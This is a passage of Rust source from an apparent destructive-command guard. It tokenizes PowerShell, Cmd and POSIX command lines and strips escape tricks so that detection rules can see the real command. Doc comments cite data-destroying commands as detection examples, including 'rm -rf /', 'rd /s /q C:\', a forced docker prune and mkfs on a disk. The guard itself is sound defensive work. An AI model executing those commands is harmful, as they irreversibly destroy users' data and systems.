            return Cow::Borrowed(command);
        };
        if token.kind == NormalizeTokenKind::Separator {
            output.push_str(raw);
            segment_has_command = false;
            command_is_assignment = false;
        } else if !segment_has_command {
            let decoded = decode_cmd_pattern_piece(raw);
            command_is_assignment = is_env_assignment(decoded.as_ref());
            segment_has_command = true;
            changed |= decoded.as_ref() != raw;
            output.push_str(decoded.as_ref());
        } else if command_is_assignment {
            // `NAME=value command ...` is not an environment-assignment
            // prefix in Cmd: Cmd attempts to execute `NAME=value`, so all
            // following words are inert argv and must not be reconstructed as
            // a second executable.
            output.push_str(raw);
        } else {
            let decoded = decode_cmd_pattern_piece(raw);
            changed |= decoded.as_ref() != raw;
            output.push_str(decoded.as_ref());
        }
        last = token.byte_range.end;
    }

    let Some(tail) = command.get(last..) else {
        return Cow::Borrowed(command);
    };
    let decoded_tail = decode_cmd_pattern_piece(tail);
    changed |= decoded_tail.as_ref() != tail;
    output.push_str(decoded_tail.as_ref());

    if changed {
        Cow::Owned(output)
    } else {
        Cow::Borrowed(command)
    }
}

/// Remove the PowerShell backtick escapes that only hid ordinary bytes of a
/// command name (dcg#294).
///
/// PowerShell strips a backtick escape before it resolves the command name, so
/// ``doc`ker system prune -af`` really runs `docker`. The regex packs match on
/// the normalized view, so a word whose executable identity a backtick was
/// splitting has to be reconstructed there.
///
/// Only escapes of ordinary word bytes are removed. A backtick before a quote,
/// a separator, `$`, or whitespace is escape syntax whose removal would change
/// the structure a later tokenizer sees — the same reason
/// [`decode_cmd_pattern_piece`] retains `^&` and friends — so those keep the
/// backtick verbatim. Verbatim single-quoted spans are left alone entirely:
/// PowerShell does not process escapes inside them.
fn decode_powershell_executable_backticks(word: &str) -> Cow<'_, str> {
    if !word.contains('`') {
        return Cow::Borrowed(word);
    }

    let mut output = String::with_capacity(word.len());
    let mut chars = word.chars();
    let mut in_single_quotes = false;
    let mut changed = false;

    while let Some(ch) = chars.next() {
        match ch {
            '\'' => {
                in_single_quotes = !in_single_quotes;
                output.push(ch);
            }
            '`' if !in_single_quotes => {
                let Some(escaped) = chars.next() else {
                    // A trailing backtick is incomplete syntax; do not guess.
                    return Cow::Borrowed(word);
                };
                if escaped.is_ascii_alphanumeric()
                    || matches!(escaped, '-' | '_' | '.' | '/' | '\\' | ':')
                {
                    output.push(escaped);
                    changed = true;
                } else {
                    output.push('`');
                    output.push(escaped);
                }
            }
            other => output.push(other),
        }
    }

    if in_single_quotes {
        // Do not reinterpret malformed/incomplete quoting.
        return Cow::Borrowed(word);
    }

    if changed {
        Cow::Owned(output)
    } else {
        Cow::Borrowed(word)
    }
}

/// Build the PowerShell matching view by de-escaping executable-position words.
///
/// Scope is deliberately narrower than the Cmd caret view: only the first word
/// of each command segment is decoded. A backtick inside an *argument* is data
/// (`git commit -m 'a`b'`) and revealing it would manufacture false positives,
/// whereas a backtick inside the command name is the only thing standing
/// between the raw text and a real execution.
fn decode_powershell_pattern_view(command: &str) -> Cow<'_, str> {
    if !command.contains('`') {
        return Cow::Borrowed(command);
    }

    let tokens = tokenize_for_shell_dialect(command, ShellDialect::PowerShell);
    if tokens.is_empty() {
        return Cow::Borrowed(command);
    }

    let mut replacements: Vec<(Range<usize>, String)> = Vec::new();
    let mut segment_has_command = false;
    let mut quoted_invocation_target = false;
    for token in &tokens {
        let Some(raw) = token.text(command) else {
            return Cow::Borrowed(command);
        };
        if token.kind == NormalizeTokenKind::Separator {
            // A leading call operator invokes its next word. An ampersand
            // after an existing command is the background operator instead;
            // it does not turn the following string expression into a call.
            quoted_invocation_target = !segment_has_command && raw == "&";
            // A closing parenthesis completes an expression; a following
            // ampersand is still backgrounding that completed command.
            segment_has_command = raw == ")";
            continue;
        }
        if segment_has_command {
            continue;
        }
        if raw == "." {
            // Dot sourcing, like the call operator, owns an executable
            // operand rather than evaluating a standalone string expression.
            quoted_invocation_target = true;
            continue;
        }
        segment_has_command = true;
        let string_expression =
            raw.starts_with(['\'', '"']) || raw.starts_with("@'") || raw.starts_with("@\"");
        if (!quoted_invocation_target && string_expression) || !raw.contains('`') {
            continue;
        }
        let decoded = decode_powershell_executable_backticks(raw);
        if decoded.as_ref() != raw {
            replacements.push((token.byte_range.clone(), decoded.into_owned()));
        }
    }

    if replacements.is_empty() {
        return Cow::Borrowed(command);
    }

    let mut output = String::with_capacity(command.len());
    let mut last = 0usize;
    for (range, replacement) in replacements {
        if range.start > last {
            output.push_str(&command[last..range.start]);
        }
        output.push_str(&replacement);
        last = range.end;
    }
    if last < command.len() {
        output.push_str(&command[last..]);
    }
    Cow::Owned(output)
}

/// Return the executable right-hand side of a simple PowerShell variable
/// assignment.
///
/// Ordinary and scoped variables plus a leading type constraint are handled.
/// More elaborate lvalues stay conservative and return `None`. Quotes and
/// backtick escapes are honored so an equals sign in data is not mistaken for
/// assignment syntax.
#[must_use]
pub(crate) fn powershell_assignment_rhs(candidate: &str) -> Option<&str> {
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;

    for (idx, ch) in candidate.char_indices() {
        if escaped {
            escaped = false;
            continue;
        }
        if ch == '`' && !in_single {
            escaped = true;
            continue;
        }

        match ch {
            '\'' if !in_double => in_single = !in_single,
            '"' if !in_single => in_double = !in_double,
            '=' if !in_single && !in_double => {
                let mut lhs = candidate[..idx].trim();
                lhs = lhs.trim_end_matches(['+', '-', '*', '/', '%', '?']);
                lhs = lhs.trim_end();

                if let Some(after_type) = lhs.strip_prefix('[').and_then(|rest| {
                    let close = rest.find(']')?;
                    Some(rest[close + 1..].trim_start())
                }) {
                    lhs = after_type;
                }
                if lhs.starts_with('$') && !lhs.bytes().any(|byte| byte.is_ascii_whitespace()) {
                    return Some(candidate[idx + 1..].trim());
                }
            }
            _ => {}
        }
    }

    None
}

/// Tokenize a command while preserving every raw token's byte span.
///
/// POSIX and unknown input deliberately use the established normalizer
/// tokenizer unchanged. PowerShell and Cmd need dialect-specific scanners so
/// their escape characters can keep whitespace, line continuations, and shell
/// metacharacters inside the same raw word. No token text is decoded here;
/// callers can slice the original command through [`NormalizeToken::text`] and
/// pass syntax-role words to [`ShellTokenDecoder::decode`].
///
/// PowerShell's `--%` token remains present as a raw word for the decoder to
/// consume. Until the next physical newline or unquoted pipeline (`|`, `|&`,
/// or `||`), semicolons and other shell metacharacters are kept in raw words;
/// native-argument whitespace and quote grouping are still tokenized
/// conservatively. The pipeline/newline is emitted as a separator and normal
/// PowerShell tokenization resumes after it.
#[must_use]
pub(crate) fn tokenize_for_shell_dialect(command: &str, dialect: ShellDialect) -> NormalizeTokens {
    match dialect {
        ShellDialect::Posix | ShellDialect::Unknown => tokenize_for_normalization(command),
        ShellDialect::PowerShell => tokenize_powershell_raw(command),
        ShellDialect::Cmd => tokenize_cmd_raw(command),
    }
}

fn tokenize_powershell_raw(command: &str) -> NormalizeTokens {
    let _phase = crate::perf::phase(crate::perf::ProfilePhase::ShellTokenization);
    let bytes = command.as_bytes();
    let len = bytes.len();
    let mut tokens = NormalizeTokens::new();
    let mut i = 0usize;
    let mut literal_mode = false;

    while i < len {
        i = skip_powershell_header_whitespace(bytes, i, len);
        if i >= len {
            break;
        }

        // A backtick immediately followed by a physical newline is a
        // PowerShell line continuation, not an argv word.  When it occurs at
        // a token boundary (for example, `& ` followed by `` `\r\n $block``),
        // consuming it as a zero-width decoded Word hides the real operand
        // from callers that intentionally inspect the next syntax token.
        // Continuations embedded inside a word remain part of that raw word
        // and are decoded by `ShellTokenDecoder` below.
        if !literal_mode
            && bytes.get(i) == Some(&b'`')
            && let Some(end) = powershell_line_continuation_end(bytes, i, len)
        {
            i = end;
            continue;
        }

        if let Some(end) = consume_raw_newline(bytes, i, len, &mut tokens) {
            // PowerShell's stop-parsing mode ends at the physical newline.
            literal_mode = false;
            i = end;
            continue;
        }

        if !literal_mode {
            if let Some(end) = consume_powershell_separator(bytes, i, len, &mut tokens) {
                i = end;
                continue;
            }
        } else if let Some(end) = powershell_pipeline_end(bytes, i, len) {
            i = push_raw_separator(&mut tokens, i, end);
            literal_mode = false;
            continue;
        }

        let start = i;
        i = if literal_mode {
            consume_powershell_literal_word(bytes, i, len)
        } else {
            consume_powershell_word(bytes, i, len)
        };

        if start == i {
            // Defensive progress guarantee for malformed or future syntax.
            i += 1;
            continue;
        }

        tokens.push(NormalizeToken {
            kind: NormalizeTokenKind::Word,
            byte_range: start..i,
        });

        if !literal_mode {
            let raw = &command[start..i];
            // PowerShell recognizes stop-parsing by the token's decoded value:
            // quoted `"--%"` and `'--%'` behave the same as bare `--%`.
            if decode_powershell_syntax_token(raw).as_ref() == "--%" {
                literal_mode = true;
            }
        }
    }

    tokens
}

#[inline]
fn powershell_line_continuation_end(bytes: &[u8], i: usize, len: usize) -> Option<usize> {
    if bytes.get(i) != Some(&b'`') {
        return None;
    }
    match bytes.get(i + 1) {
        Some(b'\n') => Some(i + 2),
        Some(b'\r') if i + 2 < len && bytes.get(i + 2) == Some(&b'\n') => Some(i + 3),
        _ => None,
    }
}

#[inline]
fn cmd_line_continuation_end(bytes: &[u8], i: usize, len: usize) -> Option<usize> {
    if bytes.get(i) != Some(&b'^') {
        return None;
    }
    raw_newline_end(bytes, i + 1, len)
}

fn tokenize_cmd_raw(command: &str) -> NormalizeTokens {
    tokenize_cmd_word_view(command, false)
}

/// An additive Cmd view in which percent references own their complete raw
/// names before word/statement splitting. Undefined variables can remain
/// literal at a command prompt, so callers must retain the ordinary raw view
/// as well; this must not replace `tokenize_for_shell_dialect(Cmd)`.
pub(crate) fn tokenize_cmd_expansion_view(command: &str) -> NormalizeTokens {
    tokenize_cmd_word_view(command, true)
}

fn tokenize_cmd_word_view(command: &str, expansion_names: bool) -> NormalizeTokens {
    let _phase = crate::perf::phase(crate::perf::ProfilePhase::ShellTokenization);
    let bytes = command.as_bytes();
    let len = bytes.len();
    let mut tokens = NormalizeTokens::new();
    let mut i = 0usize;

    while i < len {
        i = skip_shell_horizontal_whitespace(bytes, i, len);
        if i >= len {
            break;
        }

        // Like PowerShell's backtick continuation, a caret-newline at a
        // token boundary is shell syntax rather than an empty argv word.
        if let Some(end) = cmd_line_continuation_end(bytes, i, len) {
            i = end;
            continue;
        }

        if let Some(end) = consume_raw_newline(bytes, i, len, &mut tokens) {
            i = end;
            continue;
        }
        if bytes[i] == b'('
            && tokens.last().is_some_and(|previous| {
                previous.kind == NormalizeTokenKind::Word
                    && previous.byte_range.end == i
                    && previous.text(command).is_some_and(|raw| {
                        decode_cmd_syntax_token(raw).eq_ignore_ascii_case("echo")
                    })
            })
        {
            // `echo(` is Cmd's idiomatic no-space echo form; this parenthesis
            // is argument syntax, not a command-group boundary. Emit it as a
            // data word so the Cmd safe-argument masker owns the printed tail.
            tokens.push(NormalizeToken {
                kind: NormalizeTokenKind::Word,
                byte_range: i..i + 1,
            });
            i += 1;
            continue;
        }
        if let Some(end) = consume_cmd_separator(bytes, i, len, &mut tokens) {
            i = end;
            continue;
        }

        let start = i;
        i = consume_cmd_word(bytes, i, len, expansion_names);
        if start == i {
            // Defensive progress guarantee for malformed or future syntax.
            i += 1;
            continue;
        }
        tokens.push(NormalizeToken {
            kind: NormalizeTokenKind::Word,
            byte_range: start..i,
        });
    }

    tokens
}

#[inline]
fn skip_shell_horizontal_whitespace(bytes: &[u8], mut i: usize, len: usize) -> usize {
    while i < len && bytes[i].is_ascii_whitespace() && !matches!(bytes[i], b'\r' | b'\n') {
        i += 1;
    }
    i
}

fn consume_raw_newline(
    bytes: &[u8],
    i: usize,
    len: usize,
    tokens: &mut NormalizeTokens,
) -> Option<usize> {
    let end = raw_newline_end(bytes, i, len)?;
    tokens.push(NormalizeToken {
        kind: NormalizeTokenKind::Separator,
        byte_range: i..end,
    });
    Some(end)
}

#[inline]
fn raw_newline_end(bytes: &[u8], i: usize, len: usize) -> Option<usize> {
    match bytes.get(i)? {
        b'\r' if i + 1 < len && bytes[i + 1] == b'\n' => Some(i + 2),
        b'\r' | b'\n' => Some(i + 1),
        _ => None,
    }
}

fn push_raw_separator(tokens: &mut NormalizeTokens, start: usize, end: usize) -> usize {
    tokens.push(NormalizeToken {
        kind: NormalizeTokenKind::Separator,
        byte_range: start..end,
    });
    end
}

fn consume_powershell_separator(
    bytes: &[u8],
    i: usize,
    len: usize,
    tokens: &mut NormalizeTokens,
) -> Option<usize> {
    let end = match bytes[i] {
        b'|' if i + 1 < len && matches!(bytes[i + 1], b'|' | b'&') => i + 2,
        b'|' | b'&' if i + 1 < len && bytes[i + 1] == bytes[i] => i + 2,
        b'&' if i + 1 < len && bytes[i + 1] == b'>' => return None,
        b'|' | b'&' | b';' | b'(' | b')' => i + 1,
        _ => return None,
    };
    Some(push_raw_separator(tokens, i, end))
}

fn consume_cmd_separator(
    bytes: &[u8],
    i: usize,
    len: usize,
    tokens: &mut NormalizeTokens,
) -> Option<usize> {
    let end = cmd_separator_end(bytes, i, len)?;
    Some(push_raw_separator(tokens, i, end))
}

#[inline]
fn consume_shell_escape(bytes: &[u8], i: usize, len: usize) -> usize {
    // Both PowerShell's backtick and Cmd's caret consume a CRLF physical
    // newline as one continuation unit.  Consuming only the escape plus `\r`
    // would expose the remaining `\n` as a command boundary and split a word
    // that the shell joins.  LF-only continuations already take the ordinary
    // two-byte path.
    if i + 2 < len && bytes[i + 1] == b'\r' && bytes[i + 2] == b'\n' {
        i + 3
    } else {
        (i + 2).min(len)
    }
}

fn consume_powershell_word(bytes: &[u8], mut i: usize, len: usize) -> usize {
    let mut quote = PowerShellQuote::Unquoted;

    while i < len {
        let byte = bytes[i];
        match quote {
            PowerShellQuote::Unquoted => {
                if byte.is_ascii_whitespace()
                    || (!byte.is_ascii() && skip_powershell_header_whitespace(bytes, i, len) > i)
                    || powershell_separator_end(bytes, i, len).is_some()
                {
                    break;
                }
                match byte {
                    b'`' => i = consume_shell_escape(bytes, i, len),
                    b'@' => {
                        i = consume_powershell_here_string(bytes, i, len).unwrap_or(i + 1);
                    }
                    b'\'' => {
                        quote = PowerShellQuote::Single;
                        i += 1;
                    }
                    b'"' => {
                        quote = PowerShellQuote::Double;
                        i += 1;
                    }
                    _ => i += 1,
                }
            }
            PowerShellQuote::Single => {
                if byte == b'\'' {
                    if i + 1 < len && bytes[i + 1] == b'\'' {
                        i += 2;
                    } else {
                        quote = PowerShellQuote::Unquoted;
                        i += 1;
                    }
                } else {
                    i += 1;
                }
            }
            PowerShellQuote::Double => match byte {
                b'`' => i = consume_shell_escape(bytes, i, len),
                b'"' => {
                    quote = PowerShellQuote::Unquoted;
                    i += 1;
                }
                _ => i += 1,
            },
        }
    }

    i
}

/// Consume a PowerShell single- or double-quoted here-string as one raw word.
///
/// A here-string header is `@'` or `@"`, followed only by horizontal
/// whitespace and a physical newline. Its closing mark is the matching quote
/// plus `@` at the start of a later line; PowerShell does not permit the
/// closing mark to be indented. Quotes and separators in the body are literal
/// to this tokenizer. If a syntactically valid header has no closing mark, the
/// rest of the input is kept in one word so malformed input cannot expose
/// body text as executable command segments.
fn consume_powershell_here_string(bytes: &[u8], start: usize, len: usize) -> Option<usize> {
    if bytes.get(start) != Some(&b'@') {
        return None;
    }
    let quote = *bytes.get(start + 1)?;
    if !matches!(quote, b'\'' | b'"') {
        return None;
    }

    let header_newline = skip_powershell_header_whitespace(bytes, start + 2, len);
    let mut line_start = raw_newline_end(bytes, header_newline, len)?;

    while line_start < len {
        if bytes.get(line_start) == Some(&quote) && bytes.get(line_start + 1) == Some(&b'@') {
            return Some(line_start + 2);
        }

        let mut newline_start = line_start;
        while newline_start < len && !matches!(bytes[newline_start], b'\r' | b'\n') {
            newline_start += 1;
        }
        let Some(next_line_start) = raw_newline_end(bytes, newline_start, len) else {
            return Some(len);
        };
        line_start = next_line_start;
    }

    Some(len)
}

fn skip_powershell_header_whitespace(bytes: &[u8], mut i: usize, len: usize) -> usize {
    while i < len {
        let width = match bytes[i] {
            0x00..=0x7f => 1,
            0xc2..=0xdf => 2,
            0xe0..=0xef => 3,
            0xf0..=0xf4 => 4,
            _ => break,
        };
        let Some(encoded) = bytes.get(i..i + width) else {
            break;
        };
        let Ok(encoded) = std::str::from_utf8(encoded) else {
            break;
        };
        let Some(character) = encoded.chars().next() else {
            break;
        };
        if matches!(character, '\r' | '\n') || !character.is_whitespace() {
            break;
        }
        i += character.len_utf8();
    }
    i
}

fn powershell_separator_end(bytes: &[u8], i: usize, len: usize) -> Option<usize> {
    match bytes[i] {
        b'|' if i + 1 < len && matches!(bytes[i + 1], b'|' | b'&') => Some(i + 2),
        b'|' | b'&' if i + 1 < len && bytes[i + 1] == bytes[i] => Some(i + 2),
        b'&' if i + 1 < len && bytes[i + 1] == b'>' => None,
        b'|' | b'&' | b';' | b'(' | b')' => Some(i + 1),
        _ => None,
    }
}

fn consume_powershell_literal_word(bytes: &[u8], mut i: usize, len: usize) -> usize {
    let mut quote: Option<u8> = None;

    while i < len {
        let byte = bytes[i];
        if matches!(byte, b'\r' | b'\n') {
            break;
        }
        if quote.is_none() {
            if byte.is_ascii_whitespace() || powershell_pipeline_end(bytes, i, len).is_some() {
                break;
            }
        }
        if matches!(byte, b'\'' | b'"') {
            quote = if quote == Some(byte) {
                None
            } else if quote.is_none() {
                Some(byte)
            } else {
                quote
            };
        }
        i += 1;
    }

    i
}

fn powershell_pipeline_end(bytes: &[u8], i: usize, len: usize) -> Option<usize> {
    if bytes[i] != b'|' {
        return None;
    }
    Some(if i + 1 < len && matches!(bytes[i + 1], b'|' | b'&') {
        i + 2
    } else {
        i + 1
    })
}

/// End of one Cmd expansion beginning at `start`, before quote/caret or word
/// splitting. Environment-variable names may contain spaces and punctuation;
/// those bytes belong to the expansion, not to the surrounding command.
/// A closing delimiter takes precedence over a batch parameter (`%1%` names
/// the variable `1`, whereas `%1` is one batch argument). Doubled delimiters
/// and unterminated ordinary names remain literal here.
pub(crate) fn cmd_expansion_end(bytes: &[u8], start: usize) -> Option<usize> {
    let delimiter = *bytes.get(start)?;
    if !matches!(delimiter, b'%' | b'!') || bytes.get(start + 1) == Some(&delimiter) {
        return None;
    }
    let close = bytes
        .get(start + 1..)?
        .iter()
        .position(|byte| *byte == delimiter || matches!(*byte, b'\r' | b'\n'));
    if let Some(close) = close {
        let close = start + 1 + close;
        if bytes[close] == delimiter {
            return Some(close + 1);
        }
    }
    (delimiter == b'%'
        && bytes
            .get(start + 1)
            .is_some_and(|next| next.is_ascii_digit() || *next == b'*'))
    .then_some(start + 2)
}

/// Paired `%NAME%` or `!NAME!` expansion whose variable name contains no
/// command/redirection/quote metacharacters, so keeping spaces inside the
/// variable name in a single Cmd token cannot swallow a later separator or
/// redirection (e.g. `echo 50% off & rd /s /q C:\ & echo 20%`).
fn cmd_safe_paired_expansion_end(bytes: &[u8], start: usize) -> Option<usize> {
    let delimiter = *bytes.get(start)?;
    if !matches!(delimiter, b'%' | b'!') {
        return None;
    }
    let end = cmd_expansion_end(bytes, start)?;
    // Require a paired closing delimiter (`%NAME%` / `!NAME!`), not `%1`/`%*`.
    if end < start + 3 || bytes.get(end - 1) != Some(&delimiter) {
        return None;
    }
    let interior = &bytes[start + 1..end - 1];
    if interior.iter().any(|b| {
        matches!(
            *b,
            b'&' | b'|'
                | b'<'
                | b'>'
                | b';'
                | b'('
                | b')'
                | b'{'
                | b'}'
                | b'$'
                | b'"'
                | b'\r'
                | b'\n'
        )
    }) {
        return None;
    }
    Some(end)
}

fn consume_cmd_word(bytes: &[u8], mut i: usize, len: usize, expansion_names: bool) -> usize {
    let mut in_double_quotes = false;

    while i < len {
        let byte = bytes[i];
        if matches!(byte, b'%' | b'!') {
            let end = if expansion_names {
                cmd_expansion_end(bytes, i)
            } else if !in_double_quotes {
                cmd_safe_paired_expansion_end(bytes, i)
            } else {
                None
            };
            if let Some(end) = end {
                i = end;
                continue;
            }
        }
        if !in_double_quotes {
            if byte.is_ascii_whitespace() || cmd_separator_end(bytes, i, len).is_some() {
                break;
            }
            match byte {
                b'^' => {
                    // Percent expansion precedes caret removal (`^%a b%` still
                    // expands `%a b%`), whereas unquoted `^!` escapes `!`.
                    i = if bytes.get(i + 1) == Some(&b'%') {
                        let exp_end = if expansion_names {
                            cmd_expansion_end(bytes, i + 1)
                        } else {
                            cmd_safe_paired_expansion_end(bytes, i + 1)
                        };
                        exp_end.unwrap_or_else(|| consume_shell_escape(bytes, i, len))
                    } else {
                        consume_shell_escape(bytes, i, len)
                    };
                }
                b'"' => {
                    in_double_quotes = true;
                    i += 1;
                }
                _ => i += 1,
            }
        } else if byte == b'"' {
            in_double_quotes = false;
            i += 1;
        } else {
            // Carets are literal inside Cmd double quotes.
            i += 1;
        }
    }

    i
}

fn cmd_separator_end(bytes: &[u8], i: usize, len: usize) -> Option<usize> {
    match bytes[i] {
        // In Cmd redirection, the ampersand in `2>&1` / `<&0` duplicates a
        // file descriptor; it is not a command separator. This check is also
        // used while consuming a word, where the immediately preceding
        // redirect byte is available. An escaped redirect (`^>&`) is ordinary
        // argument data, however, so its following `&` remains a separator.
        b'&' if i > 0
            && matches!(bytes[i - 1], b'<' | b'>')
            && !cmd_byte_is_caret_escaped(bytes, i - 1) =>
        {
            None
        }
        b'|' | b'&' if i + 1 < len && bytes[i + 1] == bytes[i] => Some(i + 2),
        b'|' | b'&' | b'(' | b')' => Some(i + 1),
        _ => None,
    }
}

fn cmd_byte_is_caret_escaped(bytes: &[u8], index: usize) -> bool {
    let mut cursor = index;
    while cursor > 0 && bytes[cursor - 1] == b'^' {
        cursor -= 1;
    }
    (index - cursor) % 2 == 1
}

#[must_use]
pub fn tokenize_for_normalization(command: &str) -> NormalizeTokens {
    let _phase = crate::perf::phase(crate::perf::ProfilePhase::ShellTokenization);
    let bytes = command.as_bytes();
    let len = bytes.len();

    let mut tokens = NormalizeTokens::new();
    let mut i = 0;

    while i < len {
        i = skip_ascii_whitespace(bytes, i, len);
        if i >= len {
            break;
        }

        if bytes[i] == b'\n' {
            tokens.push(NormalizeToken {
                kind: NormalizeTokenKind::Separator,
                byte_range: i..i + 1,
            });
            i += 1;
            continue;
        }

        if let Some(end) = consume_separator_token(bytes, i, len, &mut tokens) {
            i = end;
            continue;
        }

        let start = i;
        let end = consume_word_token(bytes, i, len);
        i = end;

        if start < i {
            tokens.push(NormalizeToken {
                kind: NormalizeTokenKind::Word,
                byte_range: start..i,
            });
        }
    }

    tokens
}

#[inline]
#[must_use]
pub fn skip_ascii_whitespace(bytes: &[u8], mut i: usize, len: usize) -> usize {
    while i < len && bytes[i].is_ascii_whitespace() && bytes[i] != b'\n' {
        i += 1;
    }
    i
}

#[inline]
pub fn consume_separator_token(
    bytes: &[u8],
    i: usize,
    len: usize,
    tokens: &mut NormalizeTokens,
) -> Option<usize> {
    match bytes[i] {
        b'|' => {
            let end = if i + 1 < len && bytes[i + 1] == b'|' {
                i + 2
            } else {
                i + 1
            };
            tokens.push(NormalizeToken {
                kind: NormalizeTokenKind::Separator,
                byte_range: i..end,
            });
            Some(end)
        }
        b';' | b'(' | b')' => {
            tokens.push(NormalizeToken {
                kind: NormalizeTokenKind::Separator,
                byte_range: i..i + 1,
            });
            Some(i + 1)
        }
        b'&' if i + 1 < len && bytes[i + 1] == b'>' => None,
        b'&' => {
            let end = if i + 1 < len && bytes[i + 1] == b'&' {
                i + 2
            } else {
                i + 1
            };
            tokens.push(NormalizeToken {
                kind: NormalizeTokenKind::Separator,
                byte_range: i..end,
            });
            Some(end)
        }
        _ => None,
    }
}

#[inline]
#[must_use]
pub fn is_env_assignment(word: &str) -> bool {
    let Some((lhs, _value)) = word.split_once('=') else {
        return false;
    };
    let lhs = lhs.strip_suffix('+').unwrap_or(lhs);
    let name = lhs.split_once('[').map_or(lhs, |(name, subscript)| {
        if subscript.len() <= 1 || !subscript.ends_with(']') {
            return "";
        }
        name
    });
    let mut bytes = name.bytes();
    bytes
        .next()
        .is_some_and(|byte| byte.is_ascii_alphabetic() || byte == b'_')
        && bytes.all(|byte| byte.is_ascii_alphanumeric() || byte == b'_')
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum NormalizeWrapper {
    None,
    Sudo { options_ended: bool, skip_next: u8 },
    Env { options_ended: bool, skip_next: u8 },
    Command { options_ended: bool, skip_next: u8 },
    CommandQuery,
}

impl NormalizeWrapper {
    #[inline]
    #[must_use]
    pub fn from_command_word(word: &str) -> Option<Self> {
        let base_name = word.rsplit('/').next().unwrap_or(word);
        match base_name {
            "sudo" => Some(Self::Sudo {
                options_ended: false,
                skip_next: 0,
            }),
            "env" => Some(Self::Env {
                options_ended: false,
                skip_next: 0,
            }),
            "command" => Some(Self::Command {
                options_ended: false,
                skip_next: 0,
            }),
            _ => None,
        }
    }

    #[inline]
    #[must_use]
    pub fn should_skip_token(self, word: &str) -> bool {
        match self {
            Self::None | Self::CommandQuery => false,
            Self::Sudo {
                options_ended,
                skip_next,
            }
            | Self::Env {
                options_ended,
                skip_next,
            }
            | Self::Command {
                options_ended,
                skip_next,
            } => {
                if skip_next > 0 {
                    return true;
                }
                if !options_ended && word == "--" {
                    return true;
                }
                !options_ended && word.starts_with('-')
            }
        }
    }

    #[inline]
    #[must_use]
    fn advance_sudo(mut options_ended: bool, mut skip_next: u8, word: &str) -> Self {
        if skip_next > 0 {
            skip_next = skip_next.saturating_sub(1);
            return Self::Sudo {
                options_ended,
                skip_next,
            };
        }
        if !options_ended && word == "--" {
            options_ended = true;
            return Self::Sudo {
                options_ended,
                skip_next,
            };
        }
        if !options_ended && word.starts_with('-') {
            // Options that take an argument: -u USER, -g GROUP, -h HOST, -p PROMPT
            // Also support attached args: -uUSER, -gGROUP, etc (no extra token to skip).
            let takes_value = matches!(word, "-u" | "-g" | "-h" | "-p")
                || word.starts_with("-u")
                || word.starts_with("-g")
                || word.starts_with("-h")
                || word.starts_with("-p");
            if takes_value && word.len() == 2 {
                skip_next = 1;
            }
            return Self::Sudo {
                options_ended,
                skip_next,
            };
        }
        Self::Sudo {
            options_ended,
            skip_next,
        }
    }

    #[inline]
    #[must_use]
    fn advance_env(mut options_ended: bool, mut skip_next: u8, word: &str) -> Self {
        if skip_next > 0 {
            skip_next = skip_next.saturating_sub(1);
            return Self::Env {
                options_ended,
                skip_next,
            };
        }
        if !options_ended && word == "--" {
            options_ended = true;
            return Self::Env {
                options_ended,
                skip_next,
            };
        }
        if !options_ended && word.starts_with('-') {
            // `env -u NAME ...` unsets a variable (takes an argument).
            let takes_value = word == "-u" || word == "--unset" || word.starts_with("-u");
            if takes_value && (word == "-u" || word == "--unset") {
                skip_next = 1;
            }
            return Self::Env {
                options_ended,
                skip_next,
            };
        }
        Self::Env {
            options_ended,
            skip_next,
        }
    }

    #[inline]
    #[must_use]
    fn advance_command(mut options_ended: bool, skip_next: u8, word: &str) -> Self {
        let mut skip_next = skip_next;
        if skip_next > 0 {
            skip_next = skip_next.saturating_sub(1);
            return Self::Command {
                options_ended,
                skip_next,
            };
        }
        if !options_ended && word == "--" {
            options_ended = true;
            return Self::Command {
                options_ended,
                skip_next,
            };
        }
        if !options_ended && word.starts_with('-') {
            // `command -v/-V` queries command resolution (not a wrapper execution).
            if matches!(word, "-v" | "-V") {
                return Self::CommandQuery;
            }
            // `command -p` is wrapper-like (no value).
            return Self::Command {
                options_ended,
                skip_next,
            };
        }
        Self::Command {
            options_ended,
            skip_next,
        }
    }

    #[inline]
    #[must_use]
    pub fn advance(self, word: &str) -> Self {
        match self {
            Self::Sudo {
                options_ended,
                skip_next,
            } => Self::advance_sudo(options_ended, skip_next, word),
            Self::Env {
                options_ended,
                skip_next,
            } => Self::advance_env(options_ended, skip_next, word),
            Self::Command {
                options_ended,
                skip_next,
            } => Self::advance_command(options_ended, skip_next, word),
            Self::None | Self::CommandQuery => self,
        }
    }
}

/// A dequoted command word that is a path with whitespace in a directory
/// (`"/opt/my tools/rm"`) names one program: `rm` in `/opt/my tools`. Dropping
/// the quotes made it two words, `/opt/my` and `tools/rm`, so the rm rules saw
/// a command named `/opt/my`. Escape its spaces and tabs so the word
/// stays whole. Every other dequoted word with whitespace keeps the old
/// reading: `"rm -rf /"` (no directory before the space) is still read as
/// `rm -rf /`, and so is a word whose last path component is empty or holds
/// the whitespace itself (`"/usr/bin/rm -rf /"`).
///
/// So is a word that reads as a command line: one with a later part that looks
/// like an option, an absolute or home path, an assignment or shell syntax, as
/// in `"/sbin/mkfs.ext4 /dev/sdb1"`. No directory name is likely to continue
/// that way, and such text is often run later, from an array or a call.
fn keep_quoted_path_word_whole(word: String) -> String {
    let (Some(space), Some(last_slash)) = (word.find([' ', '\t']), word.rfind('/')) else {
        return word;
    };
    let basename = &word[last_slash + 1..];
    if word.contains(['\n', '\r'])
        || space > last_slash
        || !word[..space].contains('/')
        || basename.is_empty()
        || basename.contains([' ', '\t'])
        || word.contains(['=', '$', '`', ';', '|', '&', '<', '>'])
        || word
            .split([' ', '\t'])
            .skip(1)
            .any(|part| part.starts_with(['-', '/', '~']))
    {
        return word;
    }
    let mut escaped = String::with_capacity(word.len() + 4);
    for character in word.chars() {
        if matches!(character, ' ' | '\t') {
            escaped.push('\\');
        }
        escaped.push(character);
    }
    escaped
}

#[must_use]
#[allow(clippy::too_many_lines)]
#[allow(clippy::while_let_on_iterator)]
fn normalize_command_word_token_in_dialect(
    token: &str,
    dialect: ShellDialect,
    starts_command: bool,
) -> Option<String> {
    let mut out = token.to_string();
    let windows_shell = matches!(dialect, ShellDialect::PowerShell | ShellDialect::Cmd);

    // Strip line continuations (backslash + newline) anywhere in the token
    let mut changed = if out.contains("\\\n") || out.contains("\\\r\n") {
        out = out.replace("\\\n", "").replace("\\\r\n", "");
        true
    } else {
        false
    };

    let stripped = out.trim_start_matches('\\');
    if !windows_shell && !stripped.is_empty() && stripped.len() != out.len() {
